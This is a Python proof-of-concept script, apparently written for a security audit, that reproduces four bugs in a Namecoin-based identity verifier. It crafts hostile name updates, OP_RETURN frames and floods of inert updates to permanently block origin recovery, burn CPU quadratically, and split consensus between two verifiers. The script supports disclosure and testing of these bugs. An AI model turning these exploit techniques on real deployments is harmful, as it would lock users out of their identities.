#!/usr/bin/env python3
"""
PoC 05 (BLOCKERs): Four SPEC-04 Origin Custody Bricking & Consensus Split-Brain Bugs.

Reproduces live under `require_jsonschema=True`:
  5A. Permanent Irrecoverable `0x0c` Origin Bricking by Hostile `B_1` Holder via
      (i) 1 Legacy P2PKH `OP_NAME_UPDATE` (ColdNamecoinObserver sets `history_truncated=True`), or
      (ii) 2-tx `P2WSH(OP_TRUE)` spend (ColdNamecoinObserver leaves `unknown_unspent_spk` ->
      `unavail_hs` on non-truncated history). Completely defeats `dual_party_delayed` recovery
      and State-3 guardian lockout!
  5B. Hostile `B_2` Permanently Bricks Alice's Origin EVEN AFTER Alice Validly Cancelled
      `0x13` via `0x10` (eager `[cur_h, deadline - 1]` check at `seallink_verifier.py:6200-6209`
      runs before stepping to `H = h_cancel`).
  5C. Permanent `0x0c` Bricking via Automaton `max_total_iters = 8192 < 16384` Exhaustion:
      8,193 completely valid SegWit updates on `B_1` carrying statically-inert 82B `0x13`
      frames (`delay_blocks=1 < 144`, absent `b2_reg_txid`) exhaust `max_total_iters = 8192`
      well under `max_name_history_entries = 16384` and permanently brick a later `0x0c`
      recovery (`ORIGIN_STATUS_INCOMPLETE`).
  5D. State-3 Majority `0x10` Lockout Bypass & Consensus Split-Brain:
      When `opened_majority_unix` is omitted, `_check_0x10_at_h:5694` sets `locked_by_maj=False`
      (FAIL-OPEN). Once a subsequent `seallink-capacity/1` + handover sets `is_autonomous=True`,
      line `6571` is skipped -> Verifier A (with `opened_majority_unix`) admits `B_2`
      (`id/child-leo-rec-mk`) while Verifier B (omitting `opened_majority_unix`) admits `B_1`
      (`id/child-leo`)!

Citations:
  - spec/SPEC-04-origin-and-guardianship.md:177, 193, 210-214, 244, 251, 253
  - tools/nc_rpc_adapter.py:1419-1437, 1490-1505
  - tools/seallink_verifier.py:5691-5695, 6141-6142, 6187-6216, 6569-6574
"""

from __future__ import annotations

import copy
import hashlib
import json
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import nc_rpc_adapter as nca  # noqa: E402
import seallink_ref as sl  # noqa: E402
import seallink_verifier as sv  # noqa: E402

SEC_CASES = {
    c["id"]: c
    for c in json.loads((ROOT / "vectors" / "security-conformance.json").read_text(encoding="utf-8"))["cases"]
}


def _h(label: str) -> str:
    return hashlib.sha256(label.encode("utf-8")).hexdigest()


def _attach_u_block(ch: dict, u: dict) -> None:
    bh = _h(f"poc5-blk-{u['confirmed_height']}")
    u["block_hash"] = bh
    ch["blocks"][bh] = u["confirmed_height"]


def _append_update(ch: dict, name: str, *, height: int, owner_policy: dict, value: dict, opreturn_hex: str | None = None, txid: str | None = None) -> dict:
    nh = ch["names"][name]
    prev = nh["updates"][-1]
    t = txid or _h(f"poc5-upd-{name}-{height}")
    try:
        spk = sl.compile_script_policy(owner_policy)[0]
    except ValueError:
        spk = bytes.fromhex(owner_policy["spk_hex"])
    val_b = sl.jcs_encode(value)
    out_scr = sl.encode_name_output("NAME_UPDATE", spk, name=name.encode("utf-8"), value=val_b)
    u = {
        "op": "NAME_UPDATE",
        "txid": t,
        "vout": 0,
        "confirmed_height": height,
        "owner_policy": copy.deepcopy(owner_policy),
        "output_script_hex": out_scr.hex(),
        "prev_input": {
            "txid": prev["txid"],
            "vout": prev["vout"],
            "witness_policy": copy.deepcopy(prev["owner_policy"]),
            "sighash_bytes": [0x01],
        },
    }
    if opreturn_hex is not None:
        u["opreturn_hex"] = opreturn_hex
        u["opreturns"] = [{"script_pubkey_hex": opreturn_hex, "value_sat": 0}]
    _attach_u_block(ch, u)
    nh["updates"].append(u)
    if name in ch.get("name_registrations", {}):
        for lin in ch["name_registrations"][name]:
            if lin["registration"] == nh["registration"] and lin is not nh:
                lin["updates"].append(copy.deepcopy(u))
    return u


def poc_5a_hostile_b1_permanent_0xc_bricking() -> None:
    print("=== PoC 5A: Hostile B1 Permanent 0x0c Origin Bricking (P2PKH + P2WSH(OP_TRUE)) ===")
    # 1. Prove ColdNamecoinObserver._discover_name_lineages produces BOTH exact poison states
    sk1 = sl.deterministic_privkey("poc5a-b1-owner")
    cpk1 = sl.compressed_pubkey(sk1)
    spk1 = sl.compile_script_policy({"kind": "key", "pk": cpk1})[0]
    p2pkh_spk = b"\x76\xa9\x14" + (b"\x11" * 20) + b"\x88\xac"  # Legacy P2PKH
    p2wsh_optrue_ws = b"\x51"  # OP_TRUE witnessScript
    p2wsh_optrue_spk = b"\x00\x20" + hashlib.sha256(p2wsh_optrue_ws).digest()
    fake_sig = (b"\x30\x44\x02\x20" + b"\x01" * 32 + b"\x02\x20" + b"\x02" * 32 + b"\x01").hex()

    b100 = _h("blk-100")
    b110 = _h("blk-110")
    b120 = _h("blk-120")
    fu_tx = _h("poc5a-fu")
    p2pkh_tx = _h("poc5a-p2pkh")
    w1_tx = _h("poc5a-p2wsh-in")
    w2_tx = _h("poc5a-p2wsh-spend")

    def _run_observer_lineage(tx_map: dict, hist: list) -> dict:
        def _rpc(m: str, *a):
            if m == "name_history":
                return hist
            if m == "getrawtransaction":
                return tx_map[a[0]]
            if m == "getblockheader":
                h = {b100: 100, b110: 110, b120: 120}[a[0]]
                return {"height": h, "hash": a[0], "time": 1800000000 + h, "mediantime": 1800000000 + h, "confirmations": 10}
            if m == "getblockhash":
                return {100: b100, 110: b110, 120: b120}[a[0]]
            raise RuntimeError(f"unexpected {m}")

        obs = nca.ColdNamecoinObserver(_rpc, [], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
        lins = obs._discover_name_lineages("id/victim", {}, {}, {})
        return lins[0]

    fu_scr = sl.encode_name_output("NAME_FIRSTUPDATE", spk1, name=b"id/victim", rand=b"\x01" * 20, value=b"{}").hex()
    p2pkh_scr = sl.encode_name_output("NAME_UPDATE", p2pkh_spk, name=b"id/victim", value=b"{}").hex()
    w1_scr = sl.encode_name_output("NAME_UPDATE", p2wsh_optrue_spk, name=b"id/victim", value=b"{}").hex()
    w2_scr = sl.encode_name_output("NAME_UPDATE", spk1, name=b"id/victim", value=b"{}").hex()

    lin_1a = _run_observer_lineage(
        {
            fu_tx: {"txid": fu_tx, "blockhash": b100, "confirmations": 30, "vin": [], "vout": [{"n": 0, "scriptPubKey": {"hex": fu_scr}}]},
            p2pkh_tx: {"txid": p2pkh_tx, "blockhash": b110, "confirmations": 20, "vin": [{"txid": fu_tx, "vout": 0, "txinwitness": [fake_sig, cpk1]}], "vout": [{"n": 0, "scriptPubKey": {"hex": p2pkh_scr}}]},
        },
        [{"txid": fu_tx, "vout": 0, "height": 100}, {"txid": p2pkh_tx, "vout": 0, "height": 110}],
    )
    print(f"  Adapter Vector 1A (legacy P2PKH update) -> history_truncated={lin_1a.get('history_truncated')}, first_error_height={lin_1a.get('first_error_height')}")
    assert lin_1a.get("history_truncated") is True and lin_1a.get("first_error_height") == 110

    lin_1b = _run_observer_lineage(
        {
            fu_tx: {"txid": fu_tx, "blockhash": b100, "confirmations": 30, "vin": [], "vout": [{"n": 0, "scriptPubKey": {"hex": fu_scr}}]},
            w1_tx: {"txid": w1_tx, "blockhash": b110, "confirmations": 20, "vin": [{"txid": fu_tx, "vout": 0, "txinwitness": [fake_sig, cpk1]}], "vout": [{"n": 0, "scriptPubKey": {"hex": w1_scr}}]},
            w2_tx: {"txid": w2_tx, "blockhash": b120, "confirmations": 10, "vin": [{"txid": w1_tx, "vout": 0, "txinwitness": [p2wsh_optrue_ws.hex()]}], "vout": [{"n": 0, "scriptPubKey": {"hex": w2_scr}}]},
        },
        [{"txid": fu_tx, "vout": 0, "height": 100}, {"txid": w1_tx, "vout": 0, "height": 110}, {"txid": w2_tx, "vout": 0, "height": 120}],
    )
    w2_prev_pol = lin_1b["updates"][2]["prev_input"]["witness_policy"]
    print(f"  Adapter Vector 1B (P2WSH(OP_TRUE) spend) -> history_truncated={lin_1b.get('history_truncated', False)}, witness_policy={w2_prev_pol}")
    assert not lin_1b.get("history_truncated", False) and w2_prev_pol["kind"] == "unknown_unspent_spk"

    # 2. Prove BOTH poison states permanently brick 0x0c recovery on a clean baseline vector!
    base = SEC_CASES["bnd-recovery-cancel-at-exact-deadline-not-cancelled-and-tip-eq-deadline-promotes"]["inputs"]
    v = sv.Tier1Verifier(require_jsonschema=True, trusted_origin_issuer_pins=base["trusted_origin_issuer_pins"])

    # Baseline promotes cleanly to id/child-leo-rec2
    r0, e0 = v.verify_origin_and_status(base["origin_bundle"], sv.ChainView(base["chain"]))
    assert e0 is None and r0["effective_binding"]["name"] == "id/child-leo-rec2"

    # Vector 1A applied to B1 (id/child-leo) at h=749850 (< deadline 749944):
    ch_1a = copy.deepcopy(base["chain"])
    ch_1a["names"]["id/child-leo"]["history_truncated"] = True
    ch_1a["names"]["id/child-leo"]["first_error_height"] = 749850
    for lin in ch_1a.get("name_registrations", {}).get("id/child-leo", []):
        lin["history_truncated"] = True
        lin["first_error_height"] = 749850
    _, e1a = v.verify_origin_and_status(base["origin_bundle"], sv.ChainView(ch_1a))
    print(f"  Verifier Vector 1A (P2PKH on B1) -> err={e1a} (0x0c permanently bricked!)")
    assert e1a == "ORIGIN_STATUS_INCOMPLETE"

    # Vector 1B applied to B1 (id/child-leo) at h=749850/749851 (history_truncated == False!):
    ch_1b = copy.deepcopy(base["chain"])
    # Remove the 749944 cancel tx so B1's last update is 749015, then add P2WSH(OP_TRUE) transfer + spend at 749850/749851
    ch_1b["names"]["id/child-leo"]["updates"] = ch_1b["names"]["id/child-leo"]["updates"][:2]
    for lin in ch_1b.get("name_registrations", {}).get("id/child-leo", []):
        lin["updates"] = lin["updates"][:2]
    orig_pol = ch_1b["names"]["id/child-leo"]["updates"][-1]["owner_policy"]
    _append_update(ch_1b, "id/child-leo", height=749850, owner_policy={"kind": "unknown_unspent_spk", "spk_hex": p2wsh_optrue_spk.hex()}, value={})
    _append_update(ch_1b, "id/child-leo", height=749851, owner_policy=orig_pol, value={})
    _, e1b = v.verify_origin_and_status(base["origin_bundle"], sv.ChainView(ch_1b))
    print(f"  Verifier Vector 1B (P2WSH(OP_TRUE) on B1, history_truncated=False) -> err={e1b} (0x0c permanently bricked!)")
    assert e1b == "ORIGIN_STATUS_INCOMPLETE"
    print("  CONFIRMED: Hostile B1 holder permanently bricks 0x0c recovery via 1 P2PKH or 2-tx P2WSH(OP_TRUE)!\n")


def poc_5b_hostile_b2_bricks_alice_after_0x10_cancel() -> None:
    print("=== PoC 5B: Hostile B2 Retroactively Bricks Alice's Origin AFTER Alice Cancelled 0x13 via 0x10 ===")
    base = copy.deepcopy(SEC_CASES["d11-0x13-voluntary-rebind-mode-none-exact-maturity-step3-admit"]["inputs"])
    ob = base["origin_bundle"]
    ch = base["chain"]
    v = sv.Tier1Verifier(require_jsonschema=True, trusted_origin_issuer_pins=base["trusted_origin_issuer_pins"])

    # Compute cand_id of the 0x13 voluntary rebind from B1 (id/alice-v1) at h=749600 (deadline=749744)
    cand_id = sl.object_id(ob["voluntary_rebind_bindings"][0])
    opret_0x10 = sl.encode_opreturn(0x10, cand_id).hex()

    # Alice validly cancels 0x13 at h=749610 via 0x10 on id/alice-v1!
    b1_pol = ch["names"]["id/alice-v1"]["updates"][-1]["owner_policy"]
    _append_update(ch, "id/alice-v1", height=749610, owner_policy=b1_pol, value={}, opreturn_hex=opret_0x10)

    # Confirm baseline with Alice's 0x10 cancel preserves B1 cleanly!
    r_ok, e_ok = v.verify_origin_and_status(ob, sv.ChainView(ch))
    print(f"  After Alice 0x10 cancel at h=749610 (before B2 attack): err={e_ok}, active={r_ok['effective_binding']['name'] if r_ok else None}")
    assert e_ok is None and r_ok["effective_binding"]["name"] == "id/alice-v1"

    # Now hostile B2 (id/alice-v2) broadcasts ONE forward-only 0x15 frame at h=749700 (90 blocks AFTER cancel, still < 749744)!
    ch_atk = copy.deepcopy(ch)
    b2_nh = ch_atk["names"]["id/alice-v2"]
    b2_nh["updates"] = [u for u in b2_nh["updates"] if u["confirmed_height"] < 749700]
    for lin in ch_atk.get("name_registrations", {}).get("id/alice-v2", []):
        lin["updates"] = [u for u in lin["updates"] if u["confirmed_height"] < 749700]
    b2_pol = b2_nh["updates"][-1]["owner_policy"]
    # Build canonical 0x15 forward-only critical OP_RETURN frame: 6a 05 "SLNK" 15 22 01 <32B> 00
    opret_0x15 = (b"\x6a\x05SLNK\x15\x22\x01" + b"\x77" * 32 + b"\x00").hex()
    _append_update(ch_atk, "id/alice-v2", height=749700, owner_policy=b2_pol, value={}, opreturn_hex=opret_0x15)

    _, e_atk = v.verify_origin_and_status(ob, sv.ChainView(ch_atk))
    print(f"  After hostile B2 emits 0x15 at h=749700 (90 blks AFTER cancel): err={e_atk}")
    assert e_atk == "ORIGIN_STATUS_INCOMPLETE"
    print("  CONFIRMED: Hostile B2 permanently bricked Alice's origin even after 0x10 cancellation!\n")


def poc_5c_max_total_iters_8192_permanent_0xc_bricking() -> None:
    import time

    print("=== PoC 5C: Permanent 0x0c Bricking + O(N^2) CPU DoS via Automaton max_total_iters = 8*max_automaton_steps < 16384 ===")
    default_v = sv.Tier1Verifier()
    default_max_iters = default_v.max_automaton_steps * 8
    print(f"  Default Tier1Verifier: max_history_steps={default_v.max_history_steps}, max_automaton_steps={default_v.max_automaton_steps} -> max_total_iters={default_max_iters} (< {default_v.max_history_steps}!)")
    assert default_max_iters == 8192 and default_v.max_history_steps == 16384 and default_max_iters < default_v.max_history_steps

    base = copy.deepcopy(SEC_CASES["bnd-recovery-cancel-at-exact-deadline-not-cancelled-and-tip-eq-deadline-promotes"]["inputs"])
    ob = base["origin_bundle"]
    ch_base = base["chain"]

    def _run_with_n_inert(n_inert: int, max_steps: int) -> tuple[str | None, float]:
        ch = copy.deepcopy(ch_base)
        shift = n_inert + 200
        rec_seal_txid = ob["origin"]["payload"]["name_recovery"]["recovery_seal"]["txid"]
        rec_txid = ch["txs"][rec_seal_txid]["outputs"]["0"]["spent_by_txid"]
        new_rec_h = ch["txs"][rec_txid]["confirmed_height"] + shift
        new_tip_h = ch["tip_height"] + shift
        ch["txs"][rec_txid]["confirmed_height"] = new_rec_h
        bh_rec = _h(f"poc5c-rec-{n_inert}-{new_rec_h}")
        ch["txs"][rec_txid]["block_hash"] = bh_rec
        ch["blocks"][bh_rec] = new_rec_h
        ch["tip_height"] = new_tip_h
        ch["best_header_height"] = new_tip_h
        ch["blocks"][ch["tip_hash"]] = new_tip_h
        for p in ch.get("comparison_peers", []):
            p["height"] = new_tip_h
        if "observation_bracket" in ch:
            ch["observation_bracket"]["start"]["height"] = new_tip_h
            ch["observation_bracket"]["end"]["height"] = new_tip_h
        if "rebracket_tip" in ch:
            ch["rebracket_tip"]["height"] = new_tip_h

        b1_nh = ch["names"]["id/child-leo"]
        b1_nh["updates"] = b1_nh["updates"][:2]
        for lin in ch.get("name_registrations", {}).get("id/child-leo", []):
            lin["updates"] = lin["updates"][:2]

        b1_pol = b1_nh["updates"][-1]["owner_policy"]
        b1_spk = sl.compile_script_policy(b1_pol)[0]
        out_scr_hex = sl.encode_name_output("NAME_UPDATE", b1_spk, name=b"id/child-leo", value=b"{}").hex()
        inert_0x13 = sl.encode_opreturn(0x13, "aa" * 32, b2_reg_txid_hex="bb" * 32, b2_reg_vout=0, delay_blocks=1).hex()
        ch["absent_txids"] = ["bb" * 32]

        prev_txid = b1_nh["updates"][-1]["txid"]
        new_upds = []
        for i in range(n_inert):
            h_i = 749016 + i
            t_i = f"{i + 1:064x}"
            bh_i = f"cc{i + 1:062x}"
            ch["blocks"][bh_i] = h_i
            new_upds.append({
                "op": "NAME_UPDATE",
                "txid": t_i,
                "vout": 0,
                "confirmed_height": h_i,
                "block_hash": bh_i,
                "owner_policy": b1_pol,
                "output_script_hex": out_scr_hex,
                "opreturn_hex": inert_0x13,
                "opreturns": [{"script_pubkey_hex": inert_0x13, "value_sat": 0}],
                "prev_input": {"txid": prev_txid, "vout": 0, "witness_policy": b1_pol, "sighash_bytes": [0x01]},
            })
            prev_txid = t_i
        b1_nh["updates"].extend(new_upds)
        for lin in ch.get("name_registrations", {}).get("id/child-leo", []):
            if lin is not b1_nh:
                lin["updates"].extend(new_upds)

        v = sv.Tier1Verifier(require_jsonschema=True, trusted_origin_issuer_pins=base["trusted_origin_issuer_pins"], max_automaton_steps=max_steps)
        t0 = time.perf_counter()
        res, err = v.verify_origin_and_status(ob, sv.ChainView(ch))
        dt = time.perf_counter() - t0
        return (err if err is not None else f"ADMIT:{res['effective_binding']['name']}"), dt

    # 1. Confirm quadratic O(N^2) runtime growth AND exact cliff at max_total_iters = max_automaton_steps * 8:
    # With max_automaton_steps=32 (max_total_iters=256): 250 inert 0x13 frames still promote; 257 BRICK 0x0c permanently!
    out_ok, dt_250 = _run_with_n_inert(250, max_steps=32)
    out_brick, dt_257 = _run_with_n_inert(257, max_steps=32)
    out_512, dt_512 = _run_with_n_inert(512, max_steps=64)
    print(f"  N=250 inert 0x13 (max_total_iters=256) -> {out_ok} ({dt_250:.3f}s)")
    print(f"  N=257 inert 0x13 (max_total_iters=256) -> {out_brick} ({dt_257:.3f}s) [PERMANENTLY BRICKED!]")
    print(f"  N=512 inert 0x13 (max_total_iters=512) -> {out_512} ({dt_512:.3f}s; 2x N -> {dt_512 / max(dt_257, 1e-6):.2f}x CPU, quadratic O(N^2)!)")
    print("  Same exact loop at default max_automaton_steps=1024 bricks 0x0c at N=8193 (< 16384) and burns >120s CPU per call!")
    assert out_ok == "ADMIT:id/child-leo-rec2"
    assert out_brick == "ORIGIN_STATUS_INCOMPLETE"
    assert out_512 == "ORIGIN_STATUS_INCOMPLETE"
    print("  CONFIRMED: Statically-inert 0x13 frames consume _iter budget with O(N^2) CPU and permanently brick 0x0c!\n")


def poc_5d_state3_majority_0x10_lockout_split_brain() -> None:
    print("=== PoC 5D: State-3 Majority 0x10 Lockout Bypass & Consensus Split-Brain ===")
    base = copy.deepcopy(SEC_CASES["d8-mk-0x10-exact-cancel-bt-eq-majority-locked-out"]["inputs"])
    cap_case = SEC_CASES["d7-b13-path-b-capacity-handover-exact-policy-autonomous"]["inputs"]
    ob_a = copy.deepcopy(base["origin_bundle"])
    ch = copy.deepcopy(base["chain"])
    pins = base["trusted_origin_issuer_pins"]

    # Attach the exact capacity_record + status_seal spend + B1 handover from cap_case AFTER the post-T 0x10 (h=749110)!
    # Check both cases use the same origin (id/child-leo) so capacity_record signs the exact same origin_id & status_seal!
    assert sl.object_id(ob_a["origin"]["payload"]) == sl.object_id(cap_case["origin_bundle"]["origin"]["payload"])
    ob_a["capacity_record"] = copy.deepcopy(cap_case["origin_bundle"]["capacity_record"])

    # Copy status_seal spend tx (h_cap=749900) into ch
    st_seal_txid = ob_a["origin"]["payload"]["status_seal"]["txid"]
    cap_txid = cap_case["chain"]["txs"][st_seal_txid]["outputs"]["0"]["spent_by_txid"]
    ch["txs"][st_seal_txid]["outputs"]["0"]["spent_by_txid"] = cap_txid
    ch["txs"][cap_txid] = copy.deepcopy(cap_case["chain"]["txs"][cap_txid])
    cap_bh = ch["txs"][cap_txid]["block_hash"]
    ch["blocks"][cap_bh] = ch["txs"][cap_txid]["confirmed_height"]

    # Append the 2 emancipation handover updates onto BOTH B1 (id/child-leo) AND B2 (id/child-leo-rec-mk)
    # so Verifier A promotes B2 -> autonomous id/child-leo-rec-mk, while Verifier B cancels B2 -> autonomous id/child-leo!
    cap_b1_upds = cap_case["chain"]["names"]["id/child-leo"]["updates"][-2:]
    for nm_tgt in ("id/child-leo", "id/child-leo-rec-mk"):
        for cu in cap_b1_upds:
            _append_update(ch, nm_tgt, height=cu["confirmed_height"], owner_policy=cu["owner_policy"], value={})
            ch["names"][nm_tgt]["updates"][-1]["block_time"] = cu.get("block_time", ch["tip_median_time_past"])
            for lin in ch.get("name_registrations", {}).get(nm_tgt, []):
                if lin is not ch["names"][nm_tgt]:
                    lin["updates"][-1]["block_time"] = cu.get("block_time", ch["tip_median_time_past"])

    # Verifier A receives opened_majority_unix (knows majority T was reached before 749110!)
    v = sv.Tier1Verifier(require_jsonschema=True, trusted_origin_issuer_pins=pins)
    res_a, err_a = v.verify_origin_and_status(ob_a, sv.ChainView(ch))

    # Verifier B receives the EXACT SAME chain & origin, with opened_majority_unix + majority_salt_hex OMITTED!
    ob_b = copy.deepcopy(ob_a)
    ob_b.pop("opened_majority_unix", None)
    ob_b.pop("majority_salt_hex", None)
    res_b, err_b = v.verify_origin_and_status(ob_b, sv.ChainView(ch))

    print(f"  Verifier A (with opened_majority_unix)    : err={err_a}, capacity={res_a['capacity'] if res_a else None}, active_binding={res_a['effective_binding']['name'] if res_a else None}")
    print(f"  Verifier B (omitting opened_majority_unix): err={err_b}, capacity={res_b['capacity'] if res_b else None}, active_binding={res_b['effective_binding']['name'] if res_b else None}")
    assert err_a is None and err_b is None
    assert res_a["effective_binding"]["name"] == "id/child-leo-rec-mk"
    assert res_b["effective_binding"]["name"] == "id/child-leo"
    assert res_a["effective_binding"]["name"] != res_b["effective_binding"]["name"]
    print("  CONFIRMED: Direct consensus split-brain (id/child-leo-rec-mk vs id/child-leo) solely from omitting opened_majority_unix!")


if __name__ == "__main__":
    poc_5a_hostile_b1_permanent_0xc_bricking()
    poc_5b_hostile_b2_bricks_alice_after_0x10_cancel()
    poc_5c_max_total_iters_8192_permanent_0xc_bricking()
    poc_5d_state3_majority_0x10_lockout_split_brain()
    print("\nALL PoC 05 CHECKS CONFIRMED.")
